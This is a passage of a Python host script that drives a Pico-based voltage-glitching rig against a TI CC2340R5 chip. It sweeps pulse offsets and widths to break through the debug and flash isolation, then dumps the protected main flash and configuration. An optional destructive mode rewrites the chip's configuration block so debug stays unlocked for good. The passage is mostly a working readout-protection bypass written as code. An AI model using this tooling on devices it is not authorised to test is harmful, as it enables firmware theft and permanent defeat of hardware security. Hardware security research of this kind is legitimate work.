                   help="Auto-find the fastest stable PIO SWD clkdiv: sweep "
                        "slow->fast, read DPIDR N times per step, apply the "
                        "fastest that passes all N (scaled by --tune-margin). "
                        "Target must be powered and reachable over SWD.")

    # ---- SWD transport ------------------------------------------------------
    t = ap.add_argument_group("SWD transport (Pico side)")
    t.add_argument("--swd-pio", action="store_true",
                   help="Use the PIO SWD transport instead of bit-bang (faster, "
                        "deterministic). Validate on a scope before trusting it.")
    t.add_argument("--swd-pio-clkdiv", type=float, default=None,
                   help="PIO SWD clock divider; bit rate ~= 250MHz/(5*clkdiv), "
                        "e.g. 12.5 ≈ 4 MHz. Only meaningful with --swd-pio.")
    t.add_argument("--swd-pad", type=int, default=None,
                   help="SWD SWCLK half-period padding (speed). 0 = fastest "
                        "bit-bang; ~4000 ≈ 10 kHz capture speed. Omit to keep "
                        "the firmware default. Tune down until SWD still reads "
                        "reliably on your wiring.")
    t.add_argument("--swd-bringup-ms", type=int, default=None,
                   help="SWD bring-up settle (ms) before the first IDCODE. "
                        "Default 1000 (firmware). Lower it (e.g. 50) to speed up "
                        "sweeps - each 'J' shot does 3 bring-ups. --pipeline-sweep "
                        "applies 50 ms automatically unless you set this.")

    # ---- --tune-swd-pio -----------------------------------------------------
    g = ap.add_argument_group("--tune-swd-pio options")
    g.add_argument("--tune-clkdiv-min",  type=float, default=1.0,
                   help="fastest clkdiv to try (clkdiv 1 ~= 50 MHz, the PIO floor; "
                        "clkdiv 2 ~= 25 MHz)")
    g.add_argument("--tune-clkdiv-max",  type=float, default=20.0,
                   help="slowest/safest clkdiv to start from (20 ~= 2.5 MHz)")
    g.add_argument("--tune-clkdiv-step", type=float, default=0.5, help="clkdiv step")
    g.add_argument("--tune-trials",      type=int,   default=100,
                   help="DPIDR reads per step (all must match to pass)")
    g.add_argument("--tune-margin",      type=float, default=1.3,
                   help="safety factor (>=1) applied to the fastest passing clkdiv")

    # ---- power/reset timings ------------------------------------------------
    g = ap.add_argument_group("power / reset timings")
    g.add_argument("--reset-us", type=int, default=10)
    g.add_argument("--poff-us",  type=int, default=2000)
    g.add_argument("--pon-us",   type=int, default=2000)

    # ---- J-Link (needed only for --charapp) ---------------------------------
    g = ap.add_argument_group("J-Link (only for --charapp)")
    g.add_argument("--device", default="CC2340R5")
    g.add_argument("--speed",  type=int, default=4000)
    g.add_argument("--jlink-serial", default=None)

    # ---- --dump-flash -------------------------------------------------------
    g = ap.add_argument_group("--dump-flash options")
    g.add_argument("--dump-start", type=lambda s: int(s, 0), default=0x0,
                   help="start address (default 0x0)")
    g.add_argument("--dump-len",   type=lambda s: int(s, 0), default=0x1000,
                   help="length in bytes (default 0x1000)")

    # ---- --pipeline / --pipeline-sweep (shared) -----------------------------
    g = ap.add_argument_group("--pipeline / --pipeline-sweep options")
    g.add_argument("--pipeline-anchor", choices=("send", "response"), default="send",
                   help="fire anchor: 'send' (default, cmd 'K') fires off "
                        "our own 0x17 send -- zero-jitter, offset is the ROM-cycle "
                        "count to the FLBLCK ldr; 'response' (cmd 'J') fires on the "
                        "RX-ready poll (~us jitter). Offsets differ between the two.")
    g.add_argument("--pipeline-settle-ms", type=int, default=200,
                   help="settle time after POR before SWD bring-up (ms)")
    g.add_argument("--pipeline-retries",   type=int, default=1,
                   help="--pipeline: number of shots to attempt until OPEN=1. "
                        "--pipeline-sweep: shots per cell.")
    g.add_argument("--pipeline-offset-ns", type=float, default=0.0,
                   help="--pipeline: pulse offset (ns) after the fire anchor")
    g.add_argument("--pipeline-width-ns",  type=float, default=40.0,
                   help="--pipeline: pulse width (ns)")
    g.add_argument("--pipeline-omin-ns",   type=float, default=0.0,
                   help="--pipeline-sweep: min pulse offset (ns)")
    g.add_argument("--pipeline-omax-ns",   type=float, default=12000.0,
                   help="--pipeline-sweep: max pulse offset (ns)")
    g.add_argument("--pipeline-ostep-ns",  type=float, default=100.0,
                   help="--pipeline-sweep: offset step (ns)")
    g.add_argument("--pipeline-wmin-ns",   type=float, default=16.0,
                   help="--pipeline-sweep: min pulse width (ns)")
    g.add_argument("--pipeline-wmax-ns",   type=float, default=80.0,
                   help="--pipeline-sweep: max pulse width (ns)")
    g.add_argument("--pipeline-wstep-ns",  type=float, default=16.0,
                   help="--pipeline-sweep: width step (ns)")
    g.add_argument("--pipeline-continue",  action="store_true",
                   help="--pipeline-sweep: keep going after an OPEN (map the whole grid) "
                        "instead of stopping to dump on the first hit")
    g.add_argument("--pipeline-flash",     default="flash_dump.bin",
                   help="main-flash output file on success")
    g.add_argument("--pipeline-flash-len", type=lambda s: int(s, 0), default=0x80000,
                   help="main-flash dump length (default 0x80000 = 512 KB)")
    g.add_argument("--pipeline-ccfg",      default="ccfg_dump.bin",
                   help="CCFG output file on success (region 0x4E020000)")
    g.add_argument("--pipeline-csv",       default="pipeline_sweep.csv",
                   help="--pipeline-sweep: CSV log of every shot")

    # ---- CCFG unlock (destructive; with --pipeline only) --------------------
    g = ap.add_argument_group("CCFG unlock (destructive, with --pipeline only)")
    g.add_argument("--unlock-after-open", action="store_true",
                   help="DESTRUCTIVE: after a successful --pipeline shot that opens AHB-AP and "
                        "dumps flash+CCFG, modify the dumped CCFG to permissions=0xAAAAAAAA + "
                        "debugCfg.authorization=OPEN, recompute all 4 part CRCs, and PROG_CCFG "
                        "it back via SACI. Default is DRY RUN — prints the diff but does not "
                        "write. Requires --unlock-confirm to actually modify the target. The "
                        "target's current CCFG must have allowFlashProgram=ALLOW (checked from "
                        "the dumped bytes before writing).")
    g.add_argument("--unlock-confirm", action="store_true",
                   help="Together with --unlock-after-open: actually send SACI PROG_CCFG to the "
                        "target. The chip's debug-lock state changes permanently on the next POR.")
    g.add_argument("--unlock-save", default=None,
                   help="Together with --unlock-after-open: also save the modified CCFG image to "
                        "this path (useful for review in dry-run mode).")

    # ---- --charapp ----------------------------------------------------------
    g = ap.add_argument_group("--charapp options")
    g.add_argument("--charapp-offset-ns", type=float, default=0.0,
                   help="single-offset shorthand (used when --charapp-omin-ns/"
                        "--charapp-omax-ns are both omitted; they override this)")
    g.add_argument("--charapp-omin-ns",   type=float, default=None,
                   help="minimum pulse offset in ns after DIO24 rising edge")
    g.add_argument("--charapp-omax-ns",   type=float, default=None,
                   help="maximum pulse offset in ns")
    g.add_argument("--charapp-ostep-ns",  type=float, default=4.0,
                   help="offset step in ns (default 4, == 1 sample)")
    g.add_argument("--charapp-wmin-ns",   type=float, default=16.0,
                   help="minimum pulse width in ns (default 16, == 4 samples)")
    g.add_argument("--charapp-wmax-ns",   type=float, default=320.0,
                   help="maximum pulse width in ns (default 320, == 80 samples)")
    g.add_argument("--charapp-wstep-ns",  type=float, default=4.0,
                   help="pulse width step in ns (default 4, == 1 sample)")
    g.add_argument("--charapp-edge-timeout-ms", type=int, default=500,
                   help="per-edge wait timeout in ms")
    g.add_argument("--charapp-settle-ms",       type=int, default=50,
                   help="wait after POR before arming next shot (ms)")
    g.add_argument("--charapp-repeats",         type=int, default=1,
                   help="number of shots per (offset, width) cell. "
                        "At a fixed offset this is just shots per width. Default 1. "
                        "Higher values give statistical confidence per cell at a linear "
                        "cost in sweep time.")
    g.add_argument("--charapp-result-base",     type=lambda s: int(s, 0),
                   default=0x20001000,
                   help="base address of g_result in target SRAM")
    g.add_argument("--csv", default="sweep.csv",
                   help="--charapp: per-shot CSV output path")

    return ap


# ================================================================ Pico setup
def setup_pico(args):
    """Open the Pico, apply timings + optional SWD transport config.
    Returns the live Pico; caller owns pico.close()."""
    pico = Pico(args.port)
    print("[pico]", pico.ping().decode(errors="replace"))
    pico.set_timings(args.reset_us, args.poff_us, args.pon_us)
    if args.swd_pad is not None:
        print("[pico] SWD speed ->", pico.set_swd_speed(args.swd_pad).decode(errors="replace"))
    # Fast sweeps: shrink the per-shot bring-up settle unless the user set it.
    bringup_ms = args.swd_bringup_ms
    if bringup_ms is None and args.pipeline_sweep:
        bringup_ms = 50
    if bringup_ms is not None:
        print("[pico] SWD bring-up ms ->", pico.set_bringup_ms(bringup_ms).decode(errors="replace"))
    if args.swd_pio:
        print("[pico] SWD transport ->",
              pico.set_transport(True, args.swd_pio_clkdiv).decode(errors="replace"))
    return pico


# ================================================================ mode handlers
# Each handler assumes `pico` is live; main() handles pico.close() in finally.

def _simple_reply(pico, tag, fn, action):
    """Shared pattern for the trivial single-command modes: print banner,
    call fn(), decode + strip + print reply, handle TimeoutError."""
    print("[%s] %s" % (tag, action))
    try:
        reply = fn().decode(errors="replace")
    except TimeoutError as e:
        print("[%s] TIMEOUT: %s" % (tag, e)); return
    print("[%s] %s" % (tag, reply.strip()))


def run_tune_swd_pio(pico, args):
    # Target is running, so no POR is needed between probes -> short bring-up.
    pico.idle()
    pico.set_bringup_ms(20)
    rec = pico.tune_swd_pio(args.tune_clkdiv_min, args.tune_clkdiv_max,
                            args.tune_clkdiv_step, args.tune_trials, args.tune_margin)
    if rec is not None:
        print("[tune] PIO SWD now set to clkdiv=%.3f (~%.2f MHz). Re-run with "
              "--swd-pio --swd-pio-clkdiv %.3f to reuse it." % (rec, 250.0/(5.0*rec), rec))




def run_dump_flash(pico, args):
    print("[dump] AHB-AP read: start=0x%X len=0x%X -> %s"
          % (args.dump_start, args.dump_len, args.dump_flash))
    try:
        print("[dump] ahb-probe: %s" % pico.ahb_probe().decode(errors="replace").strip())
        ok, iso = pico.dump_flash(args.dump_start, args.dump_len, args.dump_flash)
    except (TimeoutError, ValueError) as e:
        print("[dump] FAILED: %s" % e); return
    if not ok:
        print("[dump] SWD transport error - is the DP up / wiring ok?")
    elif iso is not None:
        print("[dump] region isolated/firewalled at 0x%X; wrote valid bytes up to there."
              % iso)
        print("[dump] (expected in TOOLS tier with flash isolated - needs a glitch/other "
              "path to open the AHB firewall.)")
    else:
        print("[dump] OK, wrote 0x%X bytes to %s" % (args.dump_len, args.dump_flash))



def run_pipeline(pico, args):
    pcmd = b'K' if args.pipeline_anchor == "send" else b'J'
    off_s = ns_to_samp(args.pipeline_offset_ns)
    wid_s = ns_to_samp(args.pipeline_width_ns)
    tries = max(1, args.pipeline_retries)
    print("[pipeline] anchor=%s (cmd '%s') offset=%d samp (%dns) width=%d samp (%dns) settle=%dms, up to %d shot(s)"
          % (args.pipeline_anchor, pcmd.decode(), off_s, off_s*4, wid_s, wid_s*4,
             args.pipeline_settle_ms, tries))
    opened = False
    for attempt in range(tries):
        try:
            reply = pico.glitch_pipeline(off_s, wid_s,
                                         args.pipeline_settle_ms, cmd=pcmd).decode(errors="replace").strip()
        except TimeoutError as e:
            print("[pipeline] shot %d/%d TIMEOUT: %s" % (attempt+1, tries, e))
            continue
        print("[pipeline] shot %d/%d: %s" % (attempt+1, tries, reply))
        if "OPEN=1" in reply:
            opened = True
            break
    if not opened:
        print("[pipeline] no OPEN after %d shot(s) - flash still isolated." % tries)
        return
    # DP/AHB-AP are already live from the winning shot, so dump directly
    # over 'L' (no re-bring-up, which could disturb the opened state).
    pipeline_dump(pico, args)


# ------------------------------------------------------- pipeline-sweep helpers
def _sweep_ranges(args):
    """Resolve CLI ns ranges to samples. Returns None if the range is empty."""
    omin  = ns_to_samp(args.pipeline_omin_ns)
    omax  = ns_to_samp(args.pipeline_omax_ns)
    ostep = max(1, ns_to_samp(args.pipeline_ostep_ns))
    wmin  = ns_to_samp(args.pipeline_wmin_ns)
    wmax  = ns_to_samp(args.pipeline_wmax_ns)
    wstep = max(1, ns_to_samp(args.pipeline_wstep_ns))
    if omax < omin or wmax < wmin:
        return None
    return omin, omax, ostep, wmin, wmax, wstep, max(1, args.pipeline_retries)


def _sweep_write_summary(cells, csv_path):
    """Rank cells by open-rate, write <csv>_cells.csv, print the top 15."""
    ranked = sorted(cells.items(),
                    key=lambda kv: (kv[1][2] / kv[1][0] if kv[1][0] else 0, kv[1][2]),
                    reverse=True)
    sum_path = csv_path.rsplit(".", 1)[0] + "_cells.csv"
    with open(sum_path, "w", newline="") as sfh:
        sw = csv.writer(sfh)
        sw.writerow(["offset_samp", "offset_ns", "width_samp", "width_ns",
                     "shots", "fired", "opens", "open_rate"])
        for (o, w), (s, f, op) in ranked:
            sw.writerow([o, o*4, w, w*4, s, f, op, "%.4f" % (op/s if s else 0)])
    best = [kv for kv in ranked if kv[1][2] > 0]
    if best:
        print("[sweep] best cells (open-rate, top %d):" % min(15, len(best)))
        print("        %7s %6s   %5s %5s %5s   %s"
              % ("off_ns", "w_ns", "shots", "fired", "open", "rate"))
        for (o, w), (s, f, op) in best[:15]:
            print("        %7d %6d   %5d %5d %5d   %5.1f%%"
                  % (o*4, w*4, s, f, op, 100.0*op/s if s else 0))
    else:
        print("[sweep] no OPENs in any cell.")
    print("[sweep] per-cell summary CSV -> %s" % sum_path)


def run_pipeline_sweep(pico, args):
    pcmd = b'K' if args.pipeline_anchor == "send" else b'J'
    r = _sweep_ranges(args)
    if r is None:
        print("[sweep] empty range (max < min); aborting"); return
    omin, omax, ostep, wmin, wmax, wstep, tries = r
    n_off = (omax - omin) // ostep + 1
    n_wid = (wmax - wmin) // wstep + 1
    total = n_off * n_wid * tries
    print("[sweep] anchor=%s (cmd '%s')" % (args.pipeline_anchor, pcmd.decode()))
    print("[sweep] offset %d..%d step %d samp (%d..%d ns), %d steps"
          % (omin, omax, ostep, omin*4, omax*4, n_off))
    print("[sweep] width  %d..%d step %d samp (%d..%d ns), %d steps"
          % (wmin, wmax, wstep, wmin*4, wmax*4, n_wid))
    print("[sweep] %d cells x %d shot(s) = %d total; CSV -> %s"
          % (n_off*n_wid, tries, total, args.pipeline_csv))

    fh = open(args.pipeline_csv, "w", newline="")
    wr = csv.writer(fh)
    wr.writerow(["shot", "offset_samp", "offset_ns", "width_samp", "width_ns",
                 "fired", "idr", "flash0", "flash0_rc", "open", "fail", "raw"])
    shot = 0; opens = 0; fires = 0; first_open = None
    cells = {}        # (off,wid) -> [shots, fired, opens] for the ranking
    try:
        off = omin
        while off <= omax:
            wid = wmin
            while wid <= wmax:
                for _ in range(tries):
                    try:
                        reply = pico.glitch_pipeline(off, wid,
                                    args.pipeline_settle_ms, cmd=pcmd).decode(errors="replace").strip()
                    except TimeoutError as e:
                        reply = "TIMEOUT:%s" % e
                    d = parse_pipeline_reply(reply)
                    c = cells.setdefault((off, wid), [0, 0, 0])
                    c[0] += 1
                    if d["fired"]: fires += 1; c[1] += 1
                    if d["open"]:
                        opens += 1; c[2] += 1
                        if first_open is None: first_open = (off, wid)
                    wr.writerow([shot, off, off*4, wid, wid*4,
                                 "" if d["fired"] is None else int(d["fired"]),
                                 "" if d["idr"] is None else "0x%08X" % d["idr"],
                                 "" if d["flash0"] is None else "0x%08X" % d["flash0"],
                                 "" if d["flash0_rc"] is None else d["flash0_rc"],
                                 int(d["open"]), d["fail"] or "", d["raw"]])
                    fh.flush()
                    if d["open"]:
                        print("[sweep][%5d/%d] off=%6d(%6dns) w=%3d(%4dns) *** OPEN *** idr=%s flash0=%s"
                              % (shot, total, off, off*4, wid, wid*4,
                                 "0x%08X" % d["idr"] if d["idr"] is not None else "?",
                                 "0x%08X" % d["flash0"] if d["flash0"] is not None else "?"))
                    else:
                        print("[sweep][%5d/%d] off=%6d(%6dns) w=%3d(%4dns) fired=%s open=0  %s"
                              % (shot, total, off, off*4, wid, wid*4, d["fired"], d["fail"] or ""),
                              flush=True)
                    shot += 1
                    if d["open"] and not args.pipeline_continue:
                        print("[sweep] first OPEN at offset=%dns width=%dns after %d shots"
                              % (off*4, wid*4, shot))
                        pipeline_dump(pico, args, tag="[sweep]")
                        raise StopIteration
                wid += wstep
            off += ostep
    except StopIteration:
        pass
    except KeyboardInterrupt:
        print("\n[sweep] interrupted")
    finally:
        fh.close()
    print("[sweep] done: %d shots, %d fired, %d OPEN. first_open=%s  CSV=%s"
          % (shot, fires, opens,
             ("off=%dns w=%dns" % (first_open[0]*4, first_open[1]*4)) if first_open else None,
             args.pipeline_csv))
    _sweep_write_summary(cells, args.pipeline_csv)


# ------------------------------------------------------- --charapp handler
def run_charapp(pico, args):
    # Charapp-referenced 2D sweep (offset x width). Pico PORs between shots
    # and iterates offset (outer) and width (inner). Host halts the (unlocked)
    # target over AHB-AP after each falling edge and reads g_result for
    # classification.
    cls = Classifier(args.device, args.speed, args.jlink_serial)
    cls.open()
    cls.ensure_dp()

    # Resolve offset range: explicit --charapp-omin-ns / --charapp-omax-ns
    # take priority; otherwise fall back to --charapp-offset-ns as a single-
    # offset sweep (one shot per width).
    if args.charapp_omin_ns is not None and args.charapp_omax_ns is not None:
        omin_ns = args.charapp_omin_ns
        omax_ns = args.charapp_omax_ns
    else:
        omin_ns = omax_ns = args.charapp_offset_ns

    omin_s   = ns_to_samp(omin_ns)
    omax_s   = ns_to_samp(omax_ns)
    ostep_s  = max(1, ns_to_samp(args.charapp_ostep_ns))
    wmin_s   = ns_to_samp(args.charapp_wmin_ns)
    wmax_s   = ns_to_samp(args.charapp_wmax_ns)
    wstep_s  = max(1, ns_to_samp(args.charapp_wstep_ns))

    if omax_s < omin_s:
        print("[charapp] offset max (%d samp) < min (%d samp), aborting"
              % (omax_s, omin_s)); return
    if wmax_s < wmin_s:
        print("[charapp] width max (%d samp) < min (%d samp), aborting"
              % (wmax_s, wmin_s)); return

    n_offsets = (omax_s - omin_s) // ostep_s + 1
    n_widths  = (wmax_s - wmin_s) // wstep_s + 1
    repeats   = max(1, int(args.charapp_repeats))
    n_cells   = n_offsets * n_widths
    total     = n_cells * repeats
    print("[charapp] offsets %d..%d step %d samp (%d..%d ns step %d), %d steps"
          % (omin_s, omax_s, ostep_s, omin_s*4, omax_s*4, ostep_s*4, n_offsets))
    print("[charapp] widths  %d..%d step %d samp (%d..%d ns step %d), %d steps"
          % (wmin_s, wmax_s, wstep_s, wmin_s*4, wmax_s*4, wstep_s*4, n_widths))
    print("[charapp] repeats per cell: %d" % repeats)
    print("[charapp] %d cells x %d repeats = %d shots total, CSV -> %s"
          % (n_cells, repeats, total, args.csv))

    fh = open(args.csv, "w", newline="")
    w = csv.writer(fh)
    w.writerow(["shot_idx",
                "offset_samp", "offset_ns",
                "width_samp",  "width_ns",
                "fired", "fell",
                "result", "done", "expect", "runs", "test",
                "outcome"])

    pico.sweep_charapp(omin_s, omax_s, ostep_s,
                       wmin_s, wmax_s, wstep_s,
                       args.charapp_settle_ms, args.charapp_edge_timeout_ms,
                       repeats=repeats)

    # per-axis outcome tallies for the end-of-run summary.
    # per_off[offset_samp][outcome_name] -> int
    per_off = {}
    per_wid = {}

    OUTCOMES = ("SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT",
                "WEDGE", "CRASH", "NORMAL", "NO_TRIGGER", "READ_FAIL")

    def _bump(d, k, outcome):
        row = d.setdefault(k, {o: 0 for o in OUTCOMES})
        row["TOTAL"] = row.get("TOTAL", 0) + 1
        row[outcome] = row.get(outcome, 0) + 1

    hits = 0; crashes = 0; wedges = 0; normal = 0
    shot = 0
    try:
        while True:
            frame = pico.read_shot()
            if frame is None:
                print("[charapp] sweep complete (D.)"); break
            offset_s_shot, width_s, flags = frame
            fired = bool(flags & 1)
            fell  = bool(flags & 2)

            block = dict(result=0, done=0, expect=0, runs=0, test=0)
            read_ok = False
            for attempt in range(3):
                try:
                    pico.ser.timeout = 2.0
                    cls.halt_core()
                    block = cls.read_result_block(args.charapp_result_base)
                    read_ok = True
                    break
                except Exception as ex:
                    cls.invalidate()
                    # Let the DP power sequencer settle before retrying.
                    # 20 ms is enough for the CC2340 CDBG/CSYS power domain
                    # to come back after Pico POR tears it down.
                    time.sleep(0.02)
                    try: cls.ensure_dp()
                    except Exception: pass
                    if attempt == 2:
                        print("[charapp] read_result failed after 3 tries: %s" % ex)

            r = block['result']; d = block['done']; e = block['expect']
            # Finer classification: on the counter loop `result` is the
            # final value of `cnt`. A pulse that skips exactly one `adds`
            # on one iteration shifts `cnt` by ±1. Multi-iteration or
            # control-flow skips shift it by more. Register corruption
            # produces values far outside the counter range.
            delta = (r - e) if (read_ok and d == 0x00C0FFEE) else None
            if not read_ok:            outcome = "READ_FAIL"
            elif not fired:            outcome = "NO_TRIGGER"
            elif not fell:             outcome = "WEDGE"
            elif d != 0x00C0FFEE:      outcome = "CRASH"
            elif delta == 0:           outcome = "NORMAL"
            elif abs(delta) <= 3:      outcome = "SKIP_1"     # 1-instr skip zone
            elif abs(delta) <= 50:     outcome = "SKIP_FEW"   # few-instr window
            elif abs(delta) <= e:      outcome = "SKIP_MANY"  # loop-level damage
            else:                      outcome = "CORRUPT"    # register / wild value

            if outcome in ("SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT"):
                hits += 1
            elif outcome == "CRASH":   crashes += 1
            elif outcome == "WEDGE":   wedges += 1
            elif outcome == "NORMAL":  normal += 1

            _bump(per_off, offset_s_shot, outcome)
            _bump(per_wid, width_s,       outcome)

            w.writerow([shot,
                        offset_s_shot, offset_s_shot*4,
                        width_s,       width_s*4,
                        int(fired), int(fell),
                        "0x%08X" % r, "0x%08X" % d, "0x%08X" % e,
                        block['runs'], block['test'],
                        outcome])
            fh.flush()
            print("[%5d/%d] off=%6d (%6dns) w=%3d (%4dns) %-10s "
                  "result=%-6d done=0x%08X runs=%d"
                  % (shot, total,
                     offset_s_shot, offset_s_shot*4,
                     width_s, width_s*4, outcome,
                     r, d, block['runs']))

            pico.ack_shot()            # Pico PORs → DP dies → invalidate
            cls.invalidate()
            # No sleep needed here — Pico's settle_ms + charapp's boot time
            # (~200 ms before first trigger edge) give the DP ample time to
            # come back before the next frame arrives. ensure_dp() on the
            # next halt_core() rebuilds the link.
            shot += 1
    finally:
        fh.close()
        try: cls.close()
        except Exception: pass

    print("[charapp] done: %d shots -> normal=%d hits=%d crashes=%d wedges=%d"
          % (shot, normal, hits, crashes, wedges))

    # ---- summary tables --------------------------------------------------
    def _rank(d, label, n=5, by="SKIP_1"):
        # Primary sort: `by` bucket count desc. Tiebreak: total "effective"
        # (any skip/corrupt/wedge/crash) desc. Final tiebreak: key asc.
        def _score(item):
            k, c = item
            any_skip = (c.get("SKIP_1",0) + c.get("SKIP_FEW",0)
                        + c.get("SKIP_MANY",0) + c.get("CORRUPT",0))
            effective = any_skip + c.get("WEDGE",0) + c.get("CRASH",0)
            return (-c.get(by, 0), -effective, k)
        ranked = sorted(d.items(), key=_score)
        print()
        print("[charapp] Top %d %ss by %s count:" % (n, label, by))
        print("  %-4s %-11s %-6s %-6s %-6s %-7s %-8s %-7s %-6s %-6s %-7s %-7s"
              % ("Rank", label.capitalize()+" (ns)", "Samp", "Shots",
                 "SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT",
                 "WEDGE", "CRASH", "NORMAL", "SKIP_1%"))
        print("  " + "-" * 95)
        top = ranked[:n]
        for i, (k, c) in enumerate(top):
            total = c.get("TOTAL", 0) or 1
            print("  %-4d %-11d %-6d %-6d %-6d %-7d %-8d %-7d %-6d %-6d %-7d %6.1f%%"
                  % (i+1, k*4, k, c.get("TOTAL",0),
                     c.get("SKIP_1",0), c.get("SKIP_FEW",0),
                     c.get("SKIP_MANY",0), c.get("CORRUPT",0),
                     c.get("WEDGE",0), c.get("CRASH",0),
                     c.get("NORMAL",0),
                     100.0 * c.get("SKIP_1",0) / total))
        return [(k, c) for k, c in top]

    top_offs   = _rank(per_off, "offset", n=5, by="SKIP_1")
    top_widths = _rank(per_wid, "width",  n=5, by="SKIP_1")

    # ---- summary sidecar CSV --------------------------------------------
    sum_path = args.csv.rsplit(".", 1)[0] + "_summary.csv"
    with open(sum_path, "w", newline="") as sfh:
        sw = csv.writer(sfh)
        sw.writerow(["axis", "rank", "key_ns", "key_samp", "shots",
                     "SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT",
                     "WEDGE", "CRASH", "NORMAL",
                     "NO_TRIGGER", "READ_FAIL",
                     "skip1_pct", "any_skip_pct"])
        def _row(axis, rank, k, c):
            total = c.get("TOTAL", 0) or 1
            any_skip = (c.get("SKIP_1",0) + c.get("SKIP_FEW",0)
                        + c.get("SKIP_MANY",0) + c.get("CORRUPT",0))
            return [axis, rank, k*4, k, c.get("TOTAL",0),
                    c.get("SKIP_1",0), c.get("SKIP_FEW",0),
                    c.get("SKIP_MANY",0), c.get("CORRUPT",0),
                    c.get("WEDGE",0), c.get("CRASH",0),
                    c.get("NORMAL",0), c.get("NO_TRIGGER",0),
                    c.get("READ_FAIL",0),
                    "%.1f" % (100.0 * c.get("SKIP_1",0) / total),
                    "%.1f" % (100.0 * any_skip         / total)]
        for rank, (k, c) in enumerate(top_offs,   1): sw.writerow(_row("offset", rank, k, c))
        for rank, (k, c) in enumerate(top_widths, 1): sw.writerow(_row("width",  rank, k, c))
    print()
    print("[charapp] summary CSV -> %s" % sum_path)



# ================================================================ main
MODES = (
    ("tune_swd_pio",   lambda p, a: run_tune_swd_pio(p, a)),
    ("saci_probe",     lambda p, a: _simple_reply(
        p, "saci-probe", p.saci_probe,
        "Pico-driven SACI over SWD (GP18=SWCLK, GP19=SWDIO)")),
    ("blank_sweep",    lambda p, a: _simple_reply(
        p, "blank-sweep", p.blank_sweep,
        "Pico-driven VERIFY_MAIN blank-check, 256 sectors (read-only)")),
    ("tools_client",   lambda p, a: _simple_reply(
        p, "tools-client", p.tools_client,
        "Pico-driven SACI TOOLS_CLIENT + EXIT (state-changing)")),
    ("ahb_probe",      lambda p, a: _simple_reply(
        p, "ahb-probe", p.ahb_probe,
        "Pico-driven AHB-AP over SWD (GP18=SWCLK, GP19=SWDIO)")),
    ("dump_flash",     lambda p, a: run_dump_flash(p, a)),
    ("pipeline_sweep", lambda p, a: run_pipeline_sweep(p, a)),
    ("pipeline",       lambda p, a: run_pipeline(p, a)),
    ("charapp",        lambda p, a: run_charapp(p, a)),
)


def main():
    ap = build_parser()
    args = ap.parse_args()

    # Guard: --pipeline-* options require a matching --pipeline or --pipeline-sweep.
    if (any(a.startswith("--pipeline-") for a in sys.argv)
            and not (args.pipeline or args.pipeline_sweep)):
        ap.error("--pipeline-* options require --pipeline or --pipeline-sweep "
                 "(did you mean to add --pipeline-sweep?)")

    # Pick the selected mode BEFORE opening the Pico, so a no-mode invocation
    # fails fast without touching the serial port.
    handler = None
    for attr, fn in MODES:
        if getattr(args, attr):
            handler = fn
            break
    if handler is None:
        ap.error("no mode selected; pick one of --saci-probe / --tune-swd-pio / "
                 "--pipeline / --pipeline-sweep / --ahb-probe / --dump-flash / "
                 "--blank-sweep / --tools-client / --charapp (see --help).")

    pico = setup_pico(args)
    try:
        handler(pico, args)
    finally:
        try: pico.close()
        except Exception: pass


if __name__ == "__main__":
    main()
